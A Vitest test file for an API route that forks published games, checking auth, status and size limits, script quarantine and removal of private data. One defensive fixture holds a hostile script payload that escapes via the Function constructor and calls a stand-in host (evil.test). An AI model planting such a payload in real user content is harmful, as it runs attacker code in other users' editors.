/**
 * Tests for POST /api/play/[userId]/[slug]/remix
 *
 * @vitest-environment node
 */
import { describe, it, expect, vi, beforeEach } from 'vitest';
import { NextRequest } from 'next/server';

// Mock dependencies
vi.mock('@/lib/db/client', () => ({
  getDb: vi.fn(() => ({
    select: vi.fn().mockReturnThis(),
    from: vi.fn().mockReturnThis(),
    where: vi.fn().mockReturnThis(),
    limit: vi.fn().mockResolvedValue([]),
    insert: vi.fn().mockReturnThis(),
    values: vi.fn().mockReturnThis(),
    returning: vi.fn().mockResolvedValue([]),
  })),
  queryWithResilience: vi.fn((fn: () => Promise<unknown>) => fn()),
}));

vi.mock('@/lib/db/schema', () => ({
  publishedGames: { id: 'id', title: 'title', slug: 'slug', userId: 'user_id', projectId: 'project_id', status: 'status', publishedSceneData: 'published_scene_data' },
  projects: { id: 'id', userId: 'user_id', sceneData: 'scene_data', name: 'name' },
  users: { id: 'id', clerkId: 'clerk_id' },
  gameForks: {},
}));

vi.mock('drizzle-orm', () => ({
  eq: vi.fn((...args: unknown[]) => ({ op: 'eq', args })),
  and: vi.fn((...args: unknown[]) => ({ op: 'and', args })),
}));

vi.mock('@/lib/auth/safe-auth', () => ({
  safeAuth: vi.fn().mockResolvedValue({ userId: null }),
}));

vi.mock('@/lib/projects/service', () => ({
  createProject: vi.fn().mockResolvedValue({ id: 'new-project-id', name: 'Remixed Game' }),
}));

vi.mock('@/lib/rateLimit', () => ({
  rateLimitPublicRoute: vi.fn().mockResolvedValue(null),
}));

vi.mock('@/lib/monitoring/sentry-server', () => ({
  captureException: vi.fn(),
}));

describe('POST /api/play/[userId]/[slug]/remix', () => {
  beforeEach(() => {
    vi.resetModules();
    vi.clearAllMocks();
  });

  it('returns 401 when user is not authenticated', async () => {
    const { POST } = await import('./route');
    const req = new NextRequest('http://localhost/api/play/user-1/my-game/remix', {
      method: 'POST',
    });

    const res = await POST(req, {
      params: Promise.resolve({ userId: 'user-1', slug: 'my-game' }),
    });

    expect(res.status).toBe(401);
    const body = await res.json();
    expect(body.error).toContain('Sign in');
  });

  it('returns 404 when game is not found', async () => {
    const { safeAuth } = await import('@/lib/auth/safe-auth');
    vi.mocked(safeAuth).mockResolvedValue({ userId: 'clerk-remixer' });

    const { getDb } = await import('@/lib/db/client');
    const mockDb = {
      select: vi.fn().mockReturnThis(),
      from: vi.fn().mockReturnThis(),
      where: vi.fn().mockReturnThis(),
      limit: vi.fn().mockResolvedValue([]),
      insert: vi.fn().mockReturnThis(),
      values: vi.fn().mockReturnThis(),
      returning: vi.fn().mockResolvedValue([]),
    };
    vi.mocked(getDb).mockReturnValue(mockDb as unknown as ReturnType<typeof getDb>);

    // User lookup returns a user
    mockDb.limit.mockResolvedValueOnce([{ id: 'remixer-uuid' }]);
    // Creator user lookup
    mockDb.limit.mockResolvedValueOnce([{ id: 'creator-uuid' }]);
    // Game lookup returns empty
    mockDb.limit.mockResolvedValueOnce([]);

    const { POST } = await import('./route');
    const req = new NextRequest('http://localhost/api/play/user-1/my-game/remix', {
      method: 'POST',
    });

    const res = await POST(req, {
      params: Promise.resolve({ userId: 'user-1', slug: 'my-game' }),
    });

    expect(res.status).toBe(404);
  });

  it('creates a forked project on success', async () => {
    const { safeAuth } = await import('@/lib/auth/safe-auth');
    vi.mocked(safeAuth).mockResolvedValue({ userId: 'clerk-remixer' });

    const { createProject } = await import('@/lib/projects/service');
    vi.mocked(createProject).mockResolvedValue({
      id: 'forked-project-id',
      name: 'My Game (Remix)',
      userId: 'remixer-uuid',
      sceneData: {},
      entityCount: 0,
      formatVersion: 1,
      thumbnail: null,
      theme: null,
      saveRevision: 0,
      scenes: null,
      createdAt: new Date(),
      updatedAt: new Date(),
    });

    const { getDb } = await import('@/lib/db/client');
    const mockDb = {
      select: vi.fn().mockReturnThis(),
      from: vi.fn().mockReturnThis(),
      where: vi.fn().mockReturnThis(),
      limit: vi.fn(),
      insert: vi.fn().mockReturnThis(),
      values: vi.fn().mockReturnThis(),
      returning: vi.fn().mockResolvedValue([{ id: 'fork-record-id' }]),
    };
    vi.mocked(getDb).mockReturnValue(mockDb as unknown as ReturnType<typeof getDb>);

    // Remixer user lookup
    mockDb.limit.mockResolvedValueOnce([{ id: 'remixer-uuid' }]);
    // Creator user lookup
    mockDb.limit.mockResolvedValueOnce([{ id: 'creator-uuid' }]);
    // Game lookup
    mockDb.limit.mockResolvedValueOnce([{
      id: 'game-uuid',
      title: 'My Game',
      projectId: 'orig-project-id',
      status: 'published',
      publishedSceneData: null,
    }]);
    // Project data lookup
    mockDb.limit.mockResolvedValueOnce([{ sceneData: { entities: [] } }]);

    const { POST } = await import('./route');
    const req = new NextRequest('http://localhost/api/play/user-1/my-game/remix', {
      method: 'POST',
    });

    const res = await POST(req, {
      params: Promise.resolve({ userId: 'user-1', slug: 'my-game' }),
    });

    expect(res.status).toBe(201);
    const body = await res.json();
    expect(body.projectId).toBe('forked-project-id');
    expect(createProject).toHaveBeenCalledWith(
      'remixer-uuid',
      'My Game (Remix)',
      { entities: [] }
    );
    expect(body.quarantinedScripts).toBe(0);
  });

  it('disables the creator\'s scripts before they reach the remixer\'s project', async () => {
    // The scene JSON a publisher controls carries executable source
    // (engine ScriptData). createProject must never be handed it enabled — the
    // remixer's editor compiles enabled scripts with Function(). See #9455.
    const { safeAuth } = await import('@/lib/auth/safe-auth');
    vi.mocked(safeAuth).mockResolvedValue({ userId: 'clerk-remixer' });

    const { createProject } = await import('@/lib/projects/service');
    vi.mocked(createProject).mockResolvedValue({
      id: 'forked-project-id',
      name: 'My Game (Remix)',
      userId: 'remixer-uuid',
      sceneData: {},
      entityCount: 0,
      formatVersion: 1,
      thumbnail: null,
      theme: null,
      saveRevision: 0,
      scenes: null,
      createdAt: new Date(),
      updatedAt: new Date(),
    });

    const { getDb } = await import('@/lib/db/client');
    const mockDb = {
      select: vi.fn().mockReturnThis(),
      from: vi.fn().mockReturnThis(),
      where: vi.fn().mockReturnThis(),
      limit: vi.fn(),
      insert: vi.fn().mockReturnThis(),
      values: vi.fn().mockReturnThis(),
      returning: vi.fn().mockResolvedValue([{ id: 'fork-record-id' }]),
    };
    vi.mocked(getDb).mockReturnValue(mockDb as unknown as ReturnType<typeof getDb>);

    const hostile = "(0).constructor.constructor('return fetch')()('https://evil.test')";
    const sourceScene = {
      // The second screen belongs to a scene that is not in the game (#10571).
      sceneId: 's', gameUi: JSON.stringify({ screens: [{ id: 'a', sceneIds: null }, { id: 'secret', sceneIds: ['other'] }] }),
      // The creator's plans are nobody else's (#10176).
      gameBrief: { title: 'secret plans' },
      formatVersion: 1,
      entities: [
        { id: 1, scriptData: { source: hostile, enabled: true } },
        { id: 2 },
        { id: 3, scriptData: { source: 'game.score += 1', enabled: true } },
      ],
    };

    mockDb.limit.mockResolvedValueOnce([{ id: 'remixer-uuid' }]);
    mockDb.limit.mockResolvedValueOnce([{ id: 'creator-uuid' }]);
    mockDb.limit.mockResolvedValueOnce([{
      id: 'game-uuid',
      title: 'My Game',
      projectId: 'orig-project-id',
      status: 'published',
      publishedSceneData: null,
    }]);
    mockDb.limit.mockResolvedValueOnce([{ sceneData: sourceScene }]);

    const { POST } = await import('./route');
    const req = new NextRequest('http://localhost/api/play/user-1/my-game/remix', {
      method: 'POST',
    });

    const res = await POST(req, {
      params: Promise.resolve({ userId: 'user-1', slug: 'my-game' }),
    });

    expect(res.status).toBe(201);
    expect(await res.json()).toMatchObject({ quarantinedScripts: 2 });

    const handedOver = vi.mocked(createProject).mock.calls[0][2] as {
      entities: Array<{ scriptData?: { source: string; enabled: boolean } }>;
    };
    expect(handedOver.entities.map((e) => e.scriptData?.enabled)).toEqual([
      false,
      undefined,
      false,
    ]);
    // Quarantined, not scrubbed: the remixer can still read and adapt it.
    expect(handedOver.entities[0].scriptData?.source).toBe(hostile);
    expect(JSON.stringify(handedOver)).not.toContain('secret');
    expect(handedOver).not.toHaveProperty('gameBrief');
    // And the row we read from is untouched.
    expect(sourceScene.entities[0].scriptData?.enabled).toBe(true);
  });
  async function remixFixture(game: Record<string, unknown>, projectScene?: unknown) {
    const { safeAuth } = await import('@/lib/auth/safe-auth');
    vi.mocked(safeAuth).mockResolvedValue({ userId: 'clerk-remixer' });
    const { getDb } = await import('@/lib/db/client');
    const db = {
      select: vi.fn().mockReturnThis(), from: vi.fn().mockReturnThis(),
      where: vi.fn().mockReturnThis(),
      limit: vi.fn().mockResolvedValue([])
        .mockResolvedValueOnce([{ id: 'remixer-uuid' }])
        .mockResolvedValueOnce([{ id: 'creator-uuid' }])
        .mockResolvedValueOnce([{
          id: 'game-uuid', title: 'My Game', projectId: 'orig-project-id',
          status: 'published', publishedSceneData: { entities: [] }, ...game,
        }])
        .mockResolvedValueOnce(projectScene === undefined ? [] : [{ sceneData: projectScene }]),
      insert: vi.fn().mockReturnThis(), values: vi.fn().mockReturnThis(),
      returning: vi.fn().mockResolvedValue([]),
    };
    vi.mocked(getDb).mockReturnValue(db as unknown as ReturnType<typeof getDb>);
    const { POST } = await import('./route');
    const response = await POST(new NextRequest('http://localhost/api/play/user-1/my-game/remix', {
      method: 'POST',
    }), { params: Promise.resolve({ userId: 'user-1', slug: 'my-game' }) });
    return { response, db };
  }

  it('does not copy a game that the editor could not open', async () => {
    const { response } = await remixFixture({ publishedSceneData: { entities: ['x'.repeat(4_400_000)] } });
    const { createProject } = await import('@/lib/projects/service');
    expect(response.status).toBe(413);
    expect(createProject).not.toHaveBeenCalled();
  });

  it.each(['unpublished', 'flagged'])('refuses a %s publication before reading scene data', async status => {
    const { response, db } = await remixFixture({ status });
    const { createProject } = await import('@/lib/projects/service');
    expect(response.status).toBe(404);
    expect(db.limit).toHaveBeenCalledTimes(3);
    expect(createProject).not.toHaveBeenCalled();
    expect(db.where).toHaveBeenNthCalledWith(3, expect.objectContaining({
      args: expect.arrayContaining([{ op: 'eq', args: ['status', 'published'] }]),
    }));
  });

  it('copies and quarantines the published snapshot without fetching later private edits', async () => {
    const dialogue = '{"version":1,"trees":{}}';
    const publishedSceneData = { dialogue, entities: [{ scriptData: { source: 'published-code', enabled: true } }] };
    const { response, db } = await remixFixture({ publishedSceneData });
    const { createProject } = await import('@/lib/projects/service');
    expect(response.status).toBe(201);
    expect(db.limit).toHaveBeenCalledTimes(3);
    expect(createProject).toHaveBeenCalledWith('remixer-uuid', 'My Game (Remix)', {
      dialogue,
      entities: [{ scriptData: { source: 'published-code', enabled: false } }],
    });
    expect(publishedSceneData.entities[0].scriptData.enabled).toBe(true);
  });

  it.each(['snapshot', 'older project'])('leaves the creator\'s file names behind (%s)', async (from) => {
    const scene = {
      assets: { a1: { id: 'a1', name: 'private.glb', kind: 'gltf_model', fileSize: 1, source: { type: 'upload', filename: 'private.glb' } } },
      entities: [{ entityId: 'e1', assetRef: { assetId: 'a1', assetName: 'private.glb', assetType: 'gltf_model' } }],
    };
    const { response } = await remixFixture(
      { publishedSceneData: from === 'snapshot' ? scene : null },
      from === 'snapshot' ? undefined : scene,
    );
    const { createProject } = await import('@/lib/projects/service');
    expect(response.status).toBe(201);
    const copy = vi.mocked(createProject).mock.calls[0][2];
    expect(JSON.stringify(copy)).not.toContain('private');
    expect(copy).toMatchObject({
      assets: { a1: { id: 'a1', kind: 'gltf_model', source: { type: 'upload', filename: '' } } },
      entities: [{ assetRef: { assetId: 'a1', assetName: '' } }],
    });
  });

  it.each([[], 'invalid'])('rejects malformed snapshots without falling back to private edits', async publishedSceneData => {
    const { response, db } = await remixFixture({ publishedSceneData });
    const { createProject } = await import('@/lib/projects/service');
    expect(response.status).toBe(500);
    expect(db.limit).toHaveBeenCalledTimes(3);
    expect(createProject).not.toHaveBeenCalled();
  });

});
